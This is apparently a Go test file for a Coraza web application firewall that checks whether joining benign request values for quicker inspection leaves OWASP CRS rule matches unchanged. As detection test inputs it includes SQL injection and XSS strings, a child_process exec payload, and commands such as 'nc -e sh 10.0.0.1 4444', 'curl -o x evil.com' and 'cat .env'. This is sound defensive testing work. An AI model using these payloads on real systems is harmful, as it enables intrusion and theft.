package main

import (
	"encoding/base64"
	"fmt"
	"io/fs"
	"math/rand"
	"net/http/httptest"
	"os"
	"regexp"
	"slices"
	"strings"
	"sync"
	"testing"
	"unicode"
	"unicode/utf8"

	"aerish.com/coraza-waf/crs"
	"github.com/corazawaf/coraza/v3"
	"github.com/corazawaf/coraza/v3/experimental/plugins/plugintypes"
)

// plainTexts are texts of words that the rules look for, and honest ones, all of them made
// of the characters that isPlain accepts.
func plainTexts(t *testing.T, n int) []string {
	t.Helper()
	var words []string
	take := func(text string) {
		words = append(words, regexp.MustCompile(`[\w.@:-]{2,30}`).FindAllString(text, -1)...)
	}
	lists, err := fs.Glob(crs.FS, "@owasp_crs/*.data")
	if err != nil {
		t.Fatal(err)
	}
	for _, name := range lists {
		content, err := fs.ReadFile(crs.FS, name)
		if err != nil {
			t.Fatal(err)
		}
		take(string(content))
	}
	for _, name := range []string{"testdata/attack_requests.txt", "testdata/honest_requests.txt"} {
		content, err := os.ReadFile(name)
		if err != nil {
			t.Fatal(err)
		}
		take(string(content))
	}
	slices.Sort(words)
	words = slices.Compact(words)
	often := strings.Fields(`select union from where or and not like having order by group 1 2 0 3 1 5 having case when then end if sleep benchmark
		is null true in between regexp xor div insert into values drop table alter create delete update set exec declare waitfor delay
		cat ls id whoami ping curl wget nc bash sh -c -e -i -o -la python perl echo rm cd env time sudo etc passwd .env .htaccess web.config
		wp-config.php cmd.exe powershell dir type net user eval system phpinfo print readfile file_get_contents call_user_func
		javascript:alert document.cookie window.location onload onerror data:text localhost 127.0.0.1 169.254.169.254 evil.com java.lang.Runtime
		constructor prototype process.env require json.x xp_cmdshell information_schema 0x31 Budi Siti Kelas VII A 2026-01-31 10:00:00 Rp hadir a b x`)
	rng := rand.New(rand.NewSource(11))
	separators := []string{" ", " ", " ", " ", ",", ", ", ".", ":", ": ", "-", "_", "@", "  ", " - "}
	var out []string
	for _, w := range words {
		out = append(out, []string{w, w + " 1", "1 " + w}[rng.Intn(3)])
	}
	rng.Shuffle(len(out), func(i, j int) { out[i], out[j] = out[j], out[i] })
	out = out[:min(len(out), n/3)]
	for _, attack := range []string{sqliText, "' or 1=1-- -", "1' union select 1,2,3-- -", "<script>alert(1)</script>", "constructor:constructor", "eval(1)", "require('child_process').exec('id')", "<img src=x onerror=alert(1)>", "a and 1=1", "read(x)", "%72ead (1)", `\x72ead(1)`} {
		for _, code := range []string{base64.StdEncoding.EncodeToString([]byte(attack)), base64.RawURLEncoding.EncodeToString([]byte("a" + attack)), base64.RawStdEncoding.EncodeToString([]byte("ab" + attack))} {
			out = append(out, code, "x"+code, code+" a", code[:8]+" "+code[8:])
		}
	}
	for len(out) < n {
		var text strings.Builder
		for i := range 1 + rng.Intn(5) {
			if i > 0 {
				text.WriteString(separators[rng.Intn(len(separators))])
			}
			from := often
			if rng.Intn(4) == 0 {
				from = words
			}
			text.WriteString(from[rng.Intn(len(from))])
		}
		s := text.String()
		switch rng.Intn(8) {
		case 0:
			s = strings.ToUpper(s)
		case 1:
			s = strings.ReplaceAll(s, " ", "")
		case 2:
			s = strings.TrimRight(base64.StdEncoding.EncodeToString([]byte(s)), "=")
		}
		out = append(out, s)
	}
	return slices.DeleteFunc(out, func(s string) bool { return !isPlain(s) })
}

func siteRules(t *testing.T, policy string) *siteWAF {
	t.Helper()
	waf, err := buildSiteWAF(site{Domain: "a.test", Mode: "monitor", Policy: policy}, "standard", "")
	if err != nil {
		t.Fatal(err)
	}
	return waf.(*siteWAF)
}

// readsBase64 are the rules that decode a value first. joinSilent does not ask them about the
// joined text: an attack in base64 that is out of step on its own can be in step there, and
// is found then. Some of plainTexts are made for that. Honest values do not contain any.
var readsBase64 = map[int]bool{934100: true, 934101: true, 934160: true, 10134: true, 10135: true}

// The heart of the matter: a value that is called silent sets off no rule, neither as a
// value nor as a name, and nor do silent values that are joined.
func TestSilentValuesSetOffNoRule(t *testing.T) {
	texts := plainTexts(t, 5000) // 220000 were tried when this was written
	if withRace() {
		texts = texts[:500] // CI runs the tests without -race too
	}
	for _, policy := range policies {
		w := siteRules(t, policy)
		var fields []field
		look := new(quickLook)
		silent := map[bool]int{}
		for i, text := range texts {
			if w.quick.silent(look, text, false, false) {
				silent[false]++
				fields = append(fields, field{fmt.Sprintf("json.nilai.%d", i), text})
			}
			if name := "json." + text; isPlain(name) && w.quick.silentName(look, name, phpName(name)) {
				silent[true]++
				fields = append(fields, field{name, "a"})
			}
		}
		t.Logf("%s: %d of %d texts are silent as a value, %d as a name", policy, silent[false], len(texts), silent[true])
		if silent[false] < len(texts)/4 || silent[true] < len(texts)/4 {
			t.Error("too few: the test proves little")
		}
		wrong := 0
		check := func(args []field, joined bool) {
			in := &inspection{waf: w.WAF, r: httptest.NewRequest("POST", "/", nil)}
			in.r.Header.Set("User-Agent", browser)
			tx := in.newTransaction()
			defer endTransaction(tx)
			in.readHeaders(tx)
			b := newFieldBatch()
			b.args = args
			in.checkFields(tx, b)
			for _, m := range tx.MatchedRules() {
				if m.Rule().ID() == noSecretField {
					continue // it says that a field is missing, whatever the values are
				}
				for _, d := range m.MatchedDatas() {
					if strings.HasPrefix(d.Variable().Name(), "ARGS") && m.Rule().ID() != countsNames && !(joined && readsBase64[m.Rule().ID()]) {
						if wrong++; wrong < 10 {
							t.Errorf("%s: rule %d matches %s:%q = %.300q", policy, m.Rule().ID(), d.Variable().Name(), d.Key(), d.Value())
						}
					}
				}
			}
		}
		for part := range slices.Chunk(fields, 300) {
			check(part, false)
			check(w.join(look, part), true)
		}
	}
}

// unquick is a site as it was before: every value alone.
func unquick(w *siteWAF) *siteWAF {
	old := *w
	old.quick = quickRules{}
	return &old
}

// pairNumber is counted by CRS in the order of a map, so it changes from request to request.
var pairNumber = regexp.MustCompile(`_pair_\d+_`)

// atPosition puts values behind n-1 others and lists every match.
func atPosition(w *siteWAF, target string, n int, fields []field) (matches string, joined int) {
	in := &inspection{waf: w, r: httptest.NewRequest("POST", target, nil)}
	in.r.Header.Set("User-Agent", browser)
	tx := in.newTransaction()
	defer endTransaction(tx)
	in.readHeaders(tx)
	b := newFieldBatch()
	b.known.alone = n - 1
	for _, f := range fields {
		b.add(f.name, f.name, f.value)
	}
	in.checkFields(tx, b)
	for _, a := range b.args {
		if strings.HasPrefix(a.name, joinedName) {
			joined++
		}
	}
	var out []string
	for _, m := range attackMatches(tx.MatchedRules()) {
		for _, d := range m.MatchedDatas() {
			if readsBase64[m.Rule().ID()] && strings.HasPrefix(d.Key(), joinedName) {
				continue
			}
			out = append(out, fmt.Sprintf("%d %s:%s=%s", m.Rule().ID(), d.Variable().Name(), d.Key(), d.Value()))
		}
	}
	slices.Sort(out)
	return pairNumber.ReplaceAllString(strings.Join(out, "\n"), "_pair_"), joined
}

// plainAttacks are made of letters, digits and a few signs only. Those of the first line are
// found by a rule, the others are not.
var plainAttacks = []string{
	".env", ".htaccess", "web.config", "wp-config.php", "cat .env", "1 having 1", "1 order by 3", "sleep 5", "document.cookie", "xp_cmdshell",
	"curl -o x evil.com", "ping -c 5 1.1.1.1", "nc -e sh 10.0.0.1 4444", "bash -i", "whoami", "id", "Budi Santoso", "2026-01-31 10:00:00",
	"JyBvciAxPTEtLSAt", "PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg", "169.254.169.254", "java.lang.Runtime", "union select 1,2,3", "budi@example.com",
}

// Wherever a value stands, the same rules match at the same places as when every value is
// checked alone.
func TestJoinedValuesChangeNothing(t *testing.T) {
	texts := slices.Concat(plainAttacks, plainTexts(t, 1500))
	for _, r := range readCorpus(t, "attack_requests.txt") { // with all signs
		if req := r.build(t); req.URL.RawQuery != "" {
			for _, values := range req.URL.Query() {
				texts = append(texts, values...)
			}
		}
	}
	if withRace() {
		texts = texts[:200]
	}
	for _, policy := range policies {
		now := siteRules(t, policy)
		before := unquick(now)
		joined, found := 0, 0
		compare := func(target string, n int, fields []field) {
			t.Helper()
			want, none := atPosition(before, target, n, fields)
			got, some := atPosition(now, target, n, fields)
			if joined += some; none != 0 && n < fieldsAlone-len(fields) {
				t.Fatal("the old way joined something")
			}
			if strings.Contains(want, " ARGS") {
				found++
			}
			if got != want {
				t.Errorf("%s, position %d, %q\nalone:\n%s\njoined:\n%s", policy, n, fields, want, got)
			}
		}
		for i, text := range texts {
			fields := []field{{"json.siswa.1.nama", "Siti Aminah"}, {"json.siswa.2.nama", text}, {"json.siswa.3.kota", "Bandung"}}
			if i < len(plainAttacks) {
				answers := map[string]bool{}
				for _, n := range []int{4, 44, 298} { // the text is one further
					compare("/", n, fields)
					answer, _ := atPosition(now, "/", n, fields)
					answers[answer] = true
				}
				if len(answers) != 1 {
					t.Errorf("%s: the answer for %q depends on the position", policy, text)
				}
				compare("/", 300, fields)
				compare("/", 44, []field{{"satu", "Siti"}, {"dua", text}, {"tiga", "Bandung"}}) // a form
			} else if i%4 == 0 {
				compare("/", 44, fields)
			}
			if i%4 == 1 {
				compare("/", 44, []field{{"json.a", "Siti Aminah"}, {"json." + text, "a"}, {"json.b." + text + ".c", "Bandung"}})
			}
		}
		for part := range slices.Chunk(texts[:min(len(texts), 800)], 100) { // many at once
			var fields []field
			for i, text := range part {
				fields = append(fields, field{fmt.Sprintf("json.nilai.%d.isi", i), text})
			}
			compare("/", 41, fields)
		}
		twice := []field{{"json.a", "Siti"}, {"json.b", "Budi"}, {"json.A", "Ani"}, {"json.c", "Bandung"}}
		compare("/", 44, twice) // 921180
		compare("/?json.b=1", 44, []field{{"json.a", "Siti"}, {"json.b", "Budi"}, {"json.c", "Bandung"}})
		// Coraza also knows each value under the name that PHP gives it.
		compare("/", 44, []field{{"json.a", "Siti"}, {"json.kota.asal", "Budi"}, {"json.kota_asal", "Bandung"}, {"json.kota asal", "Ani"}})
		compare("/?json_b=1", 44, []field{{"json.a", "Siti"}, {"json.b", "Budi"}, {"json.c", "Bandung"}})
		compare("/", 44, []field{{"json.a", "Siti"}, {"json.time,sudo.onerror", "Budi"}, {"json.c", "Bandung"}})
		for _, value := range []string{"1 having 1", "1 or 1 or 1", "1 union select 2", "Budi"} {
			compare("/", 44, []field{{"json.a", "Siti"}, {"json.user password", value}, {"json.c", "Bandung"}})
		}
		for _, name := range []string{"json.password", "json.user.new_password", "json.csrf_token", "json.$where", "json.__proto__.x", "json.constructor.prototype", "json.a[$ne]", "json.website_url"} {
			for _, value := range []string{"Budi", "1 having 1", "or 1 = 1", "' or 1=1-- -", "https://evil.example/a.txt"} {
				compare("/", 44, []field{{"json.a", "Siti"}, {name, value}, {"json.c", "Bandung"}})
			}
		}
		t.Logf("%s: %d times values were joined, %d requests with matches", policy, joined, found)
		if !withRace() && (joined < 300 || found < 100) {
			t.Error("the test proves little")
		}
	}
}

// What a rule does with a value first has to be known here, or every value stays alone.
func TestQuickRulesKnowAllSteps(t *testing.T) {
	w := siteRules(t, "strict")
	if len(w.quick.groups) < 8 {
		t.Errorf("only %d groups of rules", len(w.quick.groups))
	}
	tests := 0
	for _, g := range w.quick.groups {
		tests += len(g.tests)
		for _, name := range strings.Fields(g.key) {
			if quickSteps[name] == nil {
				t.Errorf("transformation %s is not known", name)
			}
		}
		for _, test := range g.tests {
			if test.matches(&quickText{text: "zq"}) && test.values {
				t.Errorf("operator %.80s is not known", test.operator)
			}
		}
	}
	if tests < 150 {
		t.Errorf("only %d questions", tests)
	}
	look := new(quickLook)
	for _, honest := range []string{"Budi Santoso", "2026-01-31 10:00:00", "2026-01-31T10:00:00Z", "budi@example.com", "Jl. Melati No. 5, Bandung", "BRG-00012", "Kelas VII A", "Dikirim tanggal 5 Maret ke gudang 7."} {
		if !isPlain(honest) || !w.quick.silent(look, honest, false, false) {
			t.Errorf("%q stays alone", honest)
		}
	}
	if (&quickRules{}).silent(look, "Budi", false, false) {
		t.Error("without rules nothing is known")
	}
}

// Chained rules are asked by their first part only. If a later part looked at all arguments
// and the first at none, such a rule would be forgotten.
func TestNoChainHidesARuleAboutArguments(t *testing.T) {
	files, err := tunedCRS()
	if err != nil {
		t.Fatal(err)
	}
	chains := 0
	for _, text := range append(crsTexts(t, files), siteWAFDirectives(site{Policy: "strict"}, "strict", "")) {
		for _, chain := range chainedRules(text) {
			chains++
			var q quickRules
			if first := q.targets(strings.Fields(chain[0])[1]); first.names || first.values || len(q.selectors) > 0 {
				continue
			}
			// Every part of a virtual patch is read (vpatchfields.go), so a field that only a later
			// part asks for stays alone: TestPatchesOfEveryKindBehindManyFields.
			readByPatches := strings.Contains(chain[0], "tag:'"+patchTag+"'") && patchFieldsOf(strings.Join(chain, "\n")) != nil
			for _, link := range chain[1:] {
				if later := q.targets(strings.Fields(link)[1]); later.names || later.values || len(q.selectors) > 0 {
					// Limits on the number and size of arguments and the check of UTF-8 need a
					// variable that is never set. An exception for a value that no rule cares
					// about changes nothing.
					optional := strings.Contains(chain[0], "SecRule &TX:") || strings.Contains(chain[0], "SecRule TX:CRS_VALIDATE_UTF8_ENCODING")
					if (!optional || !strings.Contains(chain[0], `"@eq 1"`)) && !strings.Contains(link, "ctl:ruleRemoveTarget") && !readByPatches {
						t.Errorf("%.200s\n  %.200s", chain[0], link)
					}
				}
			}
		}
	}
	if chains < 50 {
		t.Errorf("only %d chained rules found", chains)
	}
}

// Rules of an own rule file are read as Coraza reads them. One that is misread would no longer
// be asked, and its values would disappear in the joined text.
func TestQuickRulesReadRulesLikeCoraza(t *testing.T) {
	const value = "gudang rahasia"
	const before = "SecRuleEngine On\nSecRequestBodyAccess On\nSecRule ARGS \"@rx ^another$\" \"id:2,phase:2,pass,nolog\"\n"
	for _, rule := range []string{
		`SecRule ARGS "@rx ^gudang rahasia$"`,
		`SecRule ARGS "^gudang rahasia$"`,
		`SecRule REQUEST_COOKIES,ARGS "@rx ^gudang rahasia$"`,
		`SecRule REQUEST_COOKIES|ARGS,ARGS_NAMES "@rx ^gudang rahasia$"`,
		`SecRule ARGS:/^json\.kode/ "@rx ^gudang rahasia$"`,
		`SecRule ARGS:'/^json\.kode/' "@rx ^gudang rahasia$"`,
		`SecRule REQUEST_COOKIES:/a|b/,ARGS:'/^json\.(?:kode|b)$/' "@rx ^gudang rahasia$"`,
		`SecRule ARGS:'json.kode' "@rx ^gudang rahasia$"`,
		`SecRule ARGS "!@rx ^[^h]*$"`,
		`SecRule ARGS "!^[^h]*$"`,
		`SecRule ARGS "! @rx Siti"`,
		`SecRule ARGS "!@pm Siti Budi"`,
		`SecRule ARGS "@endsWith rahasia"`,
	} {
		waf, err := newSiteWAF(coraza.NewWAFConfig().WithDirectives(before + rule + ` "id:1,phase:2,deny,status:403,log,msg:'x',severity:'CRITICAL',tag:'attack-generic'"`))
		rxCompiled.prepare()
		if err != nil {
			t.Fatalf("%s: %v", rule, err)
		}
		fields := []field{{"json.a", "Siti"}, {"json.kode", value}, {"json.c", "Budi"}}
		want, _ := atPosition(unquick(waf), "/", 44, fields)
		got, _ := atPosition(waf, "/", 44, fields)
		if want == "" || got != want {
			t.Errorf("%s\nalone:\n%s\njoined:\n%s", rule, want, got)
		}
	}
}

// A joined text can hold the words of many values, so the expressions that search far have
// much more to do. Texts of 1 KB cost up to five times as much as alone.
func TestLongValuesStayAlone(t *testing.T) {
	w := siteRules(t, "standard")
	for length, joins := range map[int]bool{longestPlain: true, longestPlain + 1: false, 1000: false} {
		var fields []field
		for i := range 50 {
			fields = append(fields, field{fmt.Sprintf("json.isi.%d", i), strings.Repeat("Rapat wali murid ", 100)[:length-1] + "x"})
		}
		if _, joined := atPosition(w, "/", 41, fields); joined > 0 != joins {
			t.Errorf("%d bytes: %d joined texts", length, joined)
		}
	}
}

// Sites with other switches have rules of their own, but the same questions about them. To
// read those again made the start of 50 such sites half as long again.
func TestSitesShareTheQuestions(t *testing.T) {
	off := false
	siteRules(t, "strict") // has every list
	first := siteRules(t, "standard")
	waf, err := buildSiteWAF(site{Domain: "b.test", Mode: "block", Policy: "strict", Protection: protectionCfg{Scanner: &off}}, "standard", "")
	if err != nil {
		t.Fatal(err)
	}
	if second := waf.(*siteWAF); first.quick.search == nil || first.quick.search != second.quick.search {
		t.Error("the word lists were read twice")
	}
	const expr = `(?i)\bunion\b.{1,100}?\bselect\b`
	if _, err := compileRX(plugintypes.OperatorOptions{Arguments: expr}); err != nil {
		t.Fatal(err)
	}
	if n := testing.AllocsPerRun(10, func() { _, _ = compileRX(plugintypes.OperatorOptions{Arguments: expr}) }); n > 3 {
		t.Errorf("%.0f allocations for an expression that is known", n)
	}
}

// What is remembered about a name is what the rules say about it, also when two names share a
// place or many requests ask at the same time.
func TestRememberedNamesHaveTheSameAnswer(t *testing.T) {
	names := []string{"json.password", "json.user.new_password", "json.nama", "json.siswa.0.nama", "json.siswa.1.nama", "json.siswa.1.x"}
	for i, text := range slices.Concat(plainAttacks, plainTexts(t, 2*len(nameAnswers{}))) {
		names = append(names, fmt.Sprintf("json.%d.%s", i%7, text))
	}
	names = slices.DeleteFunc(names, func(name string) bool { return !isPlain(name) })
	w := siteRules(t, "standard")
	fresh := *w
	fresh.quick.known = nil
	want := make([]bool, len(names))
	silent := 0
	for i, name := range names {
		if want[i] = fresh.silentName(new(quickLook), name, phpName(name)); want[i] {
			silent++
		}
	}
	if silent < 100 || len(names)-silent < 20 {
		t.Errorf("%d of %d names are silent: the test proves little", silent, len(names))
	}
	var all sync.WaitGroup
	for start := range 4 {
		all.Go(func() {
			look := new(quickLook)
			for n := range 3 * len(names) {
				i := (n/2 + start*97) % len(names) // each name twice in a row
				if got := w.silentName(look, names[i], phpName(names[i])); got != want[i] {
					t.Errorf("%q is silent: %v, want %v", names[i], got, want[i])
				}
			}
		})
	}
	all.Wait()
	// The memory for it has a limit.
	long := "json." + strings.Repeat("a", longestRemembered)
	w.silentName(new(quickLook), long, long)
	for i := range w.quick.known {
		if known := w.quick.known[i].Load(); known != nil && len(known.name) > longestRemembered {
			t.Errorf("%q is remembered", known.name)
		}
	}
}

// One expression for all names that rules choose says the same as each of them.
func TestChosenNamesInOneExpression(t *testing.T) {
	for _, policy := range policies {
		q := siteRules(t, policy).quick
		if len(q.selectors) == 0 {
			t.Fatal("no rule chooses names: the test proves nothing")
		}
		var each []*regexp.Regexp
		for _, expr := range q.selectors {
			each = append(each, regexp.MustCompile(expr))
		}
		names := []string{"json.password", "json.PASSWORD", "json.user[password]", "password", "json.website_url", "json.url", "json.content", "json.a.html", "json.\u017fql", "json.nama\n", ""}
		for _, text := range slices.Concat(plainAttacks, plainTexts(t, 1500)) {
			names = append(names, text, "json."+text, "json.a."+text+".password", "json."+text+".0")
		}
		found := 0
		for _, name := range names {
			want := slices.ContainsFunc(each, func(re *regexp.Regexp) bool { return re.MatchString(name) })
			if got := q.chosen(name); got != want {
				t.Errorf("%s: %q is chosen: %v, want %v", policy, name, got, want)
			}
			if want {
				found++
			}
		}
		t.Logf("%s: %d expressions, %d of %d names are chosen", policy, len(each), found, len(names))
	}
}

func TestWithoutSpaces(t *testing.T) {
	remove := quickSteps["removeWhitespace"]
	for _, text := range []string{"", " ", "a b", " a\tb\nc\vd\fe\r", "a\u00a0b", "a\xa0b", "é\u2003ü \u0085x", "\xc2", "\xa0\xa0 z", "\x1c\x1d a", "日本 語"} {
		var want strings.Builder
		for i := 0; i < len(text); {
			r, size := utf8.DecodeRuneInString(text[i:])
			if !unicode.IsSpace(r) && text[i] != 0xa0 {
				want.WriteString(text[i : i+size])
			}
			i += size
		}
		if got, ok := remove(text); got != want.String() || !ok {
			t.Errorf("%q: %q, want %q", text, got, want.String())
		}
	}
}
